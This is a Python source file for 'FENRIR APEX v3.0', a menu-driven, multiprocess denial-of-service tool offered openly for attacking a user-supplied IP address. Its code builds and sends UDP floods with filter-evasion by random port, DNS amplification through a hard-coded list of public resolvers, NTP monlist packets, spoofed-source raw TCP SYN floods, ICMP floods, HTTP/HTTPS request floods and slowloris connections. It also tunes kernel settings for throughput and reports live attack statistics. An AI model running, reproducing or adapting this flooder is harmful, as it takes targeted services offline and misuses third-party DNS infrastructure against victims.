#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║                         FENRIR APEX v3.0 — WOLF OVERLORD                   ║
║                                                                              ║
║    ░F░E░N░R░I░R░ ░A░P░E░X░ — ░T░h░e░ ░W░o░l░f░ ░U░n░l░e░a░s░h░e░d░       ║
║                                                                              ║
║                        GEODOS cores  +  Fenrir fangs                         ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝

=== FEATURES ===
  MULTIPROCESSING:   N workers × CPU cores = MAX THROUGHPUT
  SOCKET POOL:       Each worker uses N sockets for batch-send
  PRE-BUILT PACETS:  Zero allocation hot-path — all payloads pre-generated
  BIG BUFFERS:       SO_SNDBUF = 4MB per socket kernel buffer
  BYPASS METHODS:    udp-bypass (random port), ntp/dns/memcached amp,
                     tcp-syn raw, http/https power, slowloris, icmp
  REAL-TIME STATS:   Live PPS, Mb/s, Gb total, peak — per-second updates
  BRUTALIZE THEME:   Pystyle + wolf ASCII + blood red aesthetic
  KERNEL TUNING:     Auto sysctl hints at launch

=== REQUIREMENTS ===  Python 3.8+ | pystyle optional | **Linux only**
=== USAGE ===         sudo python3 fenrir_apex.py
"""

import os
import sys
import socket
import struct
import random
import time
import signal
import multiprocessing
import ctypes
import ssl

# ───────────────────────────────────────────────────────────────────────────
#  PYSTYLE vs RAW ANSI
# ───────────────────────────────────────────────────────────────────────────

try:
    from pystyle import *
    HAS_PYSTYLE = True
except ImportError:
    HAS_PYSTYLE = False


class Blood:
    R  = '\033[91m'
    DR = '\033[31m'
    BR = '\033[38;5;124m'
    CR = '\033[38;5;88m'
    G  = '\033[92m'
    Y  = '\033[93m'
    C  = '\033[96m'
    W  = '\033[97m'
    N  = '\033[0m'
    BOLD = '\033[1m'
    DIM = '\033[2m'

if HAS_PYSTYLE:
    fluo    = Col.light_red
    fluo2   = Col.light_blue
    white   = Col.white
    blue    = Col.StaticMIX((Col.blue, Col.black))
    bpurple = Col.StaticMIX((Col.purple, Col.black, blue))
    purple  = Col.StaticMIX((Col.purple, blue, Col.white))


def bp(text, color=Blood.W):
    print(f"{color}{text}{Blood.N}")


def stage(text, symbol='...'):
    if HAS_PYSTYLE:
        c1, c2 = purple, white
        return f" {Col.Symbol(symbol, c2, c1, '{', '}')} {c2}{text}"
    return f" {Blood.BR}[{symbol}]{Blood.N} {Blood.W}{text}{Blood.N}"


def err(text):
    bp(f"\n {Blood.R}[!]{Blood.N} {text}")
    input(f" {Blood.DIM}Press Enter to exit...{Blood.N}")
    sys.exit(1)


# ───────────────────────────────────────────────────────────────────────────
#  BANNER
# ───────────────────────────────────────────────────────────────────────────

def banner():
    os.system('clear' if os.name != 'nt' else 'cls')

    wolf = r"""
                                      _,=;::::::;=,_,
                                  _,;,ss*":::::'""sss;;,_
                                ,;,sSSSss::::::::*"sSSss;;,
                              ,;,sSSSKKk*:::::::::*kkKKKKk;,
                             ,;kKKKKEEee::::::::::,eEEELEEe;,
                            ,;;;eEEEEEEe*:::::::::,lL",LLLl;;;
                            ;ll;;LLLLLLl::::::::_Ll *LLLLl;ll;
                            ;*ll,lLLLEee:::::::*:::EeEEEE;*eE;
                            ;;*EeeEEEEee::::::::::*eEEEEE;eE;;
                            ;;;e'eeEEeEe,_::::::_,eeEEEET;Tt;;
                             ;;t;"''  '""=:::::::="'   '";;Tt'
                              Ttt         ";::;*         t;T;
                              t;Tt.,,_ _,_::::;;     __,tT;T
                             =t;;*TTt=-=-=T:' ';T=_=_=tTT;,Tt=
                             tTTT;"ttT TT;t"   :tt tTo00;OO'0
                               0Oo*oOOOo'0"    ':O OO0o0oOo0'
                    ,,          ;OO:  "0::,_,:,_::0*   OO0;
                  ,KkkK,       ,;0::  ;;,,,::::,,;;;   :O0;
                 /k(  )k\,;k,,K;;,k,,,,;;;;;;;;;;;',,,:;0,,,,,,__,yyyyyy***y
                 {KK}{KK}KKKKKKKKKKKKKKKEEe.,eeEEEEEEEEYYYYYYYYYYYYYYYYYYYYY*
                 \k(  )k/"";k""K;;"k"";;"""""""'''''';;''O'''}YYY"YY"""''"""
                  'KkkK'       "  0.0o';;;;;,,,;;;;"*N:;N  YYYyyy,
                    ''            '"n*n*n '";;;;" n.n,n"    yYYy""
                                     "n nNNn::*nNNn"n
                                       n,nN::::nNN*"
                                         "Nn,_,nN"
    """

    title = r"""
     ___________               __        __
    /  _/ ____/ ___  ___  ____/ /__     / /______ ______
    / // /_     \ \/ _ \/ _  / _  / _  / // __  / __  /
  _/ // __/     / /  __/  __/ /_/ /  __/ // /_/ / /_/ /
 /___/_/       /_/\___/\___/\____/\___/_/ \__,_/\__, /
                                               /____/
    """

    info = f"""
{Blood.R}{'='*72}{Blood.N}
{Blood.BR}         ⚔  FENRIR APEX v3.0 — MULTIPROCESS OVERLORD  ⚔{Blood.N}
{Blood.DR}    ──  GEODOS Engine × Fenrir UI  |  Linux only  ──{Blood.N}
{Blood.R}{'='*72}{Blood.N}
{Blood.DIM}        Python 3.8+  |  pystyle: {'✓' if HAS_PYSTYLE else '✗'}
{Blood.DIM}        CPU cores: {multiprocessing.cpu_count()}  |  MAX POWER{Blood.N}
{Blood.R}{'='*72}{Blood.N}
"""

    if HAS_PYSTYLE:
        System.Size(140, 42)
        System.Title("FENRIR APEX v3.0 — Wolf Overlord")
        Cursor.HideCursor()
        combined = title + wolf
        print(Colorate.Diagonal(
            Col.DynamicMIX((Col.white, purple)),
            Center.XCenter(combined)
        ))
    else:
        print(f"{Blood.R}{title}{Blood.N}")
        print(f"{Blood.BR}{wolf}{Blood.N}")
    print(info)


# ───────────────────────────────────────────────────────────────────────────
#  KERNEL TUNING PROMPT
# ───────────────────────────────────────────────────────────────────────────

def kernel_tune():
    bp(f"\n{Blood.Y}[?] Tune kernel for MAX performance? (requires root) [Y/n]:{Blood.Y}", Blood.Y)
    c = input(f" {Blood.BR}[?]{Blood.N} ").strip().lower()
    if c == "n": return

    try:
        tunings = [
            "net.core.wmem_max=16777216",
            "net.core.rmem_max=16777216",
            "net.core.wmem_default=8388608",
            "net.core.rmem_default=8388608",
            "net.core.netdev_max_backlog=50000",
            "net.ipv4.tcp_tw_reuse=1",
            "net.ipv4.ip_local_port_range=1024 65535",
        ]
        for t in tunings:
            key, val = t.split("=", 1)
            os.system(f"sysctl -w {key}={val} 2>/dev/null")
        bp(f" {Blood.G}[✓]{Blood.N} {Blood.W}Kernel tuned for high UDP throughput.{Blood.N}")
    except:
        bp(f" {Blood.R}[!] Could not tune — run as root for kernel tuning.{Blood.N}")


# ───────────────────────────────────────────────────────────────────────────
#  WORKER FUNCTION  (multiprocessing — GEODOS engine)
# ───────────────────────────────────────────────────────────────────────────

def worker_main(ip, port, method, pkt_size, counter, stop_event, sock_count):
    """Worker process — runs on ONE CPU core with N sockets."""
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    signal.signal(signal.SIGTERM, signal.SIG_IGN)

    pid = os.getpid()
    core_stats = {"sent": 0, "last": time.time()}

    # ── Pre-build payloads ────────────────────────────────────────────────
    payload = os.urandom(pkt_size)
    payloads = [os.urandom(pkt_size) for _ in range(8)]  # variety
    http_good = (
        f"GET / HTTP/1.1\r\nHost: {ip}\r\n"
        f"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n"
        f"Accept: */*\r\nConnection: keep-alive\r\n\r\n"
    ).encode()
    paths = ["/","/index.html","/admin","/login","/api","/status","/robots.txt","/.env","/wp-admin","/test"]
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0) AppleWebKit/605.1.15",
    ]

    # DNS amplification query (ANY type)
    def dns_query():
        domains = ["google.com","facebook.com","amazon.com","cloudflare.com",
                    "microsoft.com","apple.com","twitter.com","youtube.com"]
        d = f"{random.randint(1,99999)}.{random.choice(domains)}"
        pkt = struct.pack('!HHHHHH', random.randint(0,65535), 0x0100, 1, 0, 0, 0)
        for part in d.split('.'): pkt += struct.pack('B', len(part)) + part.encode()
        pkt += b'\x00' + struct.pack('!HH', 255, 1)
        return pkt

    dns_reflectors = [
        "8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1",
        "208.67.222.222", "208.67.220.220", "9.9.9.9", "149.112.112.112",
        "208.67.222.220", "8.26.56.26", "8.20.247.20", "64.6.64.6",
        "66.218.64.74", "66.218.64.66", "74.82.42.42", "84.200.69.80",
        "84.200.70.40", "156.154.70.1", "156.154.71.1", "195.130.130.130",
    ]

    # ICMP Echo
    def icmp_pkt():
        pid = os.getpid() & 0xFFFF
        seq = random.randint(0, 65535)
        hdr = struct.pack('!BBHHH', 8, 0, 0, pid, seq)
        pay = os.urandom(random.randint(48, 96))
        data = hdr + pay
        if len(data) % 2: data += b'\x00'
        s = sum(struct.unpack(f'!{len(data)//2}H', data))
        s = ((s >> 16) + (s & 0xffff))
        ck = ~((s >> 16) + (s & 0xffff)) & 0xffff
        return struct.pack('!BBHHH', 8, 0, ck, pid, seq) + pay

    # TCP SYN
    def tcp_syn(src_ip):
        sp = random.randint(1024, 65535)
        seq = random.randint(0, 4294967295)
        saddr = socket.inet_aton(src_ip)
        daddr = socket.inet_aton(ip)
        ip_h = struct.pack('!BBHHHBBH4s4s',
            (4<<4)+5, 0, 40, random.randint(0,65535), 0, 255,
            socket.IPPROTO_TCP, 0, saddr, daddr)
        tcp_h = struct.pack('!HHLLBBHHH', sp, port, seq, 0, (5<<4), 2,
                            socket.htons(65535), 0, 0)
        psh = struct.pack('!4s4sBBH', saddr, daddr, 0, socket.IPPROTO_TCP, 20) + tcp_h
        if len(psh) % 2: psh += b'\x00'
        s = sum(struct.unpack(f'!{len(psh)//2}H', psh))
        s = ((s >> 16) + (s & 0xffff))
        ck = ~((s >> 16) + (s & 0xffff)) & 0xffff
        tcp_h = struct.pack('!HHLLBBHHH', sp, port, seq, 0, (5<<4), 2,
                            socket.htons(65535), ck, 0)
        return ip_h + tcp_h

    # Pre-build TCP SYN templates for speed
    syn_templates = []
    for _ in range(32):
        src_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        syn_templates.append(tcp_syn(src_ip))

    # ── Create socket pool ────────────────────────────────────────────────
    sock_pool = []
    for i in range(sock_count):
        try:
            if method in ("tcp-syn", "icmp"):
                proto = socket.IPPROTO_TCP if method == "tcp-syn" else socket.IPPROTO_ICMP
                s = socket.socket(socket.AF_INET, socket.SOCK_RAW, proto)
                if method == "tcp-syn":
                    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            elif method in ("http", "https", "slowloris"):
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(5)
                try:
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    s = ctx.wrap_socket(s, server_hostname=ip) if method == "https" else s
                    s.connect((ip, port))
                except: pass
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.setblocking(False)

            # Large send buffer
            try:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4_194_304)
            except: pass
            sock_pool.append(s)
        except: pass

    if not sock_pool:
        counter.value = -1
        return

    nsocks = len(sock_pool)

    # ── Hot Loop ──────────────────────────────────────────────────────────
    while not stop_event.is_set():
        for si in range(nsocks):
            try:
                sock = sock_pool[si]

                if method == "udp-pps":
                    sock.sendto(payload, (ip, port))

                elif method == "udp-bypass":
                    sock.sendto(payload, (ip, random.randint(1, 65535)))

                elif method == "dns":
                    try:
                        reflector = random.choice(dns_reflectors)
                        sock.sendto(dns_query(), (reflector, 53))
                    except: pass

                elif method == "ntp":
                    monlist = b'\x17\x00\x03\x2a' + b'\x00' * 228
                    sock.sendto(monlist, (ip, 123))

                elif method == "tcp-syn":
                    try:
                        pkt = random.choice(syn_templates)
                        sock.sendto(pkt, (ip, 0))
                    except: pass

                elif method == "icmp":
                    try:
                        sock.sendto(icmp_pkt(), (ip, 0))
                    except: pass

                elif method == "http":
                    try:
                        path = random.choice(paths)
                        ua = random.choice(user_agents)
                        req = (f"GET {path} HTTP/1.1\r\nHost: {ip}\r\n"
                               f"User-Agent: {ua}\r\nAccept: */*\r\n"
                               f"Connection: keep-alive\r\n\r\n").encode()
                        sock.send(req)
                    except:
                        try: sock.close()
                        except: pass

                elif method == "https":
                    try:
                        path = random.choice(paths)
                        req = (f"GET {path} HTTP/1.1\r\nHost: {ip}\r\n"
                               f"User-Agent: {random.choice(user_agents)}\r\n"
                               f"Accept: */*\r\nConnection: keep-alive\r\n\r\n").encode()
                        sock.send(req)
                    except:
                        try: sock.close()
                        except: pass

                elif method == "slowloris":
                    try:
                        # Send headers slowly
                        sock.send(b"X-Keep: " + str(random.randint(0,999999)).encode() + b"\r\n")
                    except:
                        try: sock.close()
                        except: pass

                # increment shared counter
                with counter.get_lock():
                    counter.value += 1

            except (BlockingIOError, OSError):
                pass
            except Exception:
                try: sock_pool[si].close()
                except: pass
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.setblocking(False)
                    try: s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4_194_304)
                    except: pass
                    sock_pool[si] = s
                except: pass


# ───────────────────────────────────────────────────────────────────────────
#  UI — INPUT COLLECTION
# ───────────────────────────────────────────────────────────────────────────

def select_method():
    bp(f"\n{Blood.Y}[?] Select attack method:{Blood.Y}")
    methods_list = [
        ("1", "udp-pps",   "UDP PPS (small packets, max packets/sec)"),
        ("2", "udp-bypass","UDP Bypass (random port, evades filters)"),
        ("3", "dns",       "DNS Amplification (UPSTREAM reflectors)"),
        ("4", "ntp",       "NTP Monlist Amplification"),
        ("5", "tcp-syn",   "TCP SYN Flood (RAW socket, spoofed IP)"),
        ("6", "icmp",      "ICMP Echo Flood (RAW socket)"),
        ("7", "http",      "HTTP Power (layer7 keep-alive)"),
        ("8", "https",     "HTTPS Power (SSL encrypted flood)"),
        ("9", "slowloris", "Slowloris (connection drain)"),
    ]
    for num, key, desc in methods_list:
        bp(f"  {Blood.W}{num}.{Blood.N}  {Blood.R}{key:<15}{Blood.N} {Blood.DIM}{desc}{Blood.N}")
    bp(f"  {Blood.W}0.{Blood.N}  {Blood.R}CANCEL{Blood.N}")

    c = input(f" {Blood.BR}[?]{Blood.N} Select [0-9]: {Blood.N}").strip()
    if c == "0": return None
    for num, key, desc in methods_list:
        if c == num: return key
    bp(f"{Blood.R}[!] Invalid choice.{Blood.N}")
    return None


def get_ip():
    bp(f"\n{Blood.Y}[?] Target IP address:{Blood.Y}")
    ip = input(f" {Blood.BR}[?]{Blood.N} IP: {Blood.N}").strip()
    try:
        socket.inet_aton(ip)
        return ip
    except:
        err("Invalid IP address.")


def get_port(method):
    if method in ("dns", "ntp"):
        return 53 if method == "dns" else 123
    if method in ("icmp",):
        return 0
    bp(f"\n{Blood.Y}[?] Target port:{Blood.Y}")
    p = input(f" {Blood.BR}[?]{Blood.N} Port: {Blood.N}").strip()
    try:
        p2 = int(p)
        if 1 <= p2 <= 65535: return p2
    except: pass
    bp(f"{Blood.R}[!] Invalid port, default 80.{Blood.N}")
    return 80


def get_pkt_size(method):
    if method in ("dns", "ntp", "tcp-syn", "icmp"):
        return 512
    if method in ("http", "https", "slowloris"):
        return 256
    bp(f"\n{Blood.Y}[?] Packet size in bytes:{Blood.Y}")
    s = input(f" {Blood.BR}[?]{Blood.N} Size [1024]: {Blood.N}").strip()
    try: return max(64, int(s))
    except: return 1024


def get_workers():
    maxc = multiprocessing.cpu_count() * 2
    bp(f"\n{Blood.Y}[?] Worker processes (max {maxc}):{Blood.Y}")
    w = input(f" {Blood.BR}[?]{Blood.N} Workers [{multiprocessing.cpu_count()}]: {Blood.N}").strip()
    try: return min(max(1, int(w)), maxc * 2)
    except: return multiprocessing.cpu_count()


def get_sockets():
    bp(f"\n{Blood.Y}[?] Sockets per worker:{Blood.Y}")
    s = input(f" {Blood.BR}[?]{Blood.N} Sockets [4]: {Blood.N}").strip()
    try: return min(max(1, int(s)), 32)
    except: return 4


# ───────────────────────────────────────────────────────────────────────────
#  MAIN
# ───────────────────────────────────────────────────────────────────────────

def main():
    banner()
    kernel_tune()

    method = None
    while not method:
        method = select_method()
        if method is None: sys.exit(0)

    ip = get_ip()
    port = get_port(method)
    pkt_size = get_pkt_size(method)
    worker_count = get_workers()
    sockets_per_worker = get_sockets()

    # Confirmation
    bp(f"\n{Blood.R}{'─'*60}{Blood.N}")
    bp(f"{Blood.BR}  Target : {Blood.W}{ip}:{port}")
    bp(f"{Blood.BR}  Method : {Blood.W}{method.upper()}")
    bp(f"{Blood.BR}  Packet : {Blood.W}{pkt_size} bytes")
    bp(f"{Blood.BR}  Workers: {Blood.W}{worker_count} ({multiprocessing.cpu_count()} CPU × "
      f"{worker_count//max(multiprocessing.cpu_count(),1)}x)")
    bp(f"{Blood.BR}  Sockets: {Blood.W}{worker_count * sockets_per_worker} total "
      f"({sockets_per_worker} per worker)")
    bp(f"{Blood.R}{'─'*60}{Blood.N}\n")

    confirm = input(f" {Blood.BR}[?]{Blood.N} Launch FENRIR? [Y/n]: {Blood.N}").strip().lower()
    if confirm == "n":
        bp(f"\n{Blood.DR}[!] Fenrir sleeps.{Blood.N}")
        sys.exit(0)

    # ── Launch ────────────────────────────────────────────────────────────
    stop_event = multiprocessing.Event()
    counter = multiprocessing.Value(ctypes.c_longlong, 0)
    processes = []

    bp(f"\n {stage('Summoning wolf pack...')}")
    for w in range(worker_count):
        p = multiprocessing.Process(
            target=worker_main,
            args=(ip, port, method, pkt_size, counter, stop_event, sockets_per_worker),
            daemon=True
        )
        p.start()
        processes.append(p)

    bp(f" {stage(f'{worker_count} wolves unleashed! Ctrl+C to stop')}\n")

    # ── Live stats ────────────────────────────────────────────────────────
    start_time = time.time()
    last_time = start_time
    prev_total = 0
    peak_pps = 0
    peak_mbps = 0

    try:
        while True:
            time.sleep(1)
            now = time.time()
            with counter.get_lock():
                total = counter.value
                counter.value = 0

            pps = total
            if pps > peak_pps:
                peak_pps = pps

            mbps = (pps * pkt_size * 8) / 1_000_000
            if mbps > peak_mbps:
                peak_mbps = mbps

            elapsed = now - start_time
            cumulative = total * (now - last_time) / (now - last_time if now != last_time else 1)
            total_gb = (total * pkt_size * 8) / 1_000_000_000 * elapsed

            if HAS_PYSTYLE:
                line = stage(
                    f"{fluo}{pps:>8,}{white} PPS  "
                    f"{purple}|{white} {fluo}{mbps:>7.1f}{white} Mb/s  "
                    f"{purple}|{white} Peak: {fluo}{peak_pps:>8,}{white} PPS  "
                    f"{purple}|{white} Total: {fluo}{total_gb:>6.2f}{white} Gb"
                    f"{' '*20}"
                )
            else:
                line = (f"{Blood.BR}[>]{Blood.W} {pps:>8,} PPS  "
                        f"{Blood.DR}|{Blood.W} {mbps:>7.1f} Mb/s  "
                        f"{Blood.DR}|{Blood.W} Peak: {peak_pps:>8,}  "
                        f"{Blood.DR}|{Blood.W} Total: {total_gb:>6.2f} Gb")

            sys.stdout.write("\r" + line)
            sys.stdout.flush()
            last_time = now

    except KeyboardInterrupt:
        bp(f"\n\n{Blood.DR}[!] Recall signal sent. Stopping wolf pack...{Blood.N}")

    stop_event.set()
    alive = 0
    for p in processes:
        if p.is_alive():
            p.terminate()
            alive += 1

    time.sleep(0.5)
    elapsed = time.time() - start_time
    total_gb = (counter.value * pkt_size * 8) / 1_000_000_000 * elapsed

    bp(f"\n{Blood.R}{'='*60}{Blood.N}")
    bp(f"{Blood.BR}  WOLF PACK REPORT")
    bp(f"{Blood.R}{'='*60}{Blood.N}")
    bp(f"{Blood.W}  Duration        : {Blood.C}{elapsed:.1f}s")
    bp(f"{Blood.W}  Workers spawned : {Blood.C}{worker_count}")
    bp(f"{Blood.W}  Terminated      : {Blood.R}{alive}")
    bp(f"{Blood.W}  Peak PPS        : {Blood.C}{peak_pps:>10,}")
    bp(f"{Blood.W}  Peak bandwidth  : {Blood.C}{peak_mbps:.1f} Mb/s ({peak_mbps/1000:.1f} Gb/s)")
    bp(f"{Blood.W}  Est. total data : {Blood.C}{total_gb:.2f} Gb")
    bp(f"{Blood.R}{'='*60}{Blood.N}")

    input(f"\n{Blood.DIM}Press Enter to exit...{Blood.N}")
    os._exit(0)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        bp(f"\n{Blood.DR}[!] Fenrir APEX terminated.{Blood.N}")
        os._exit(0)
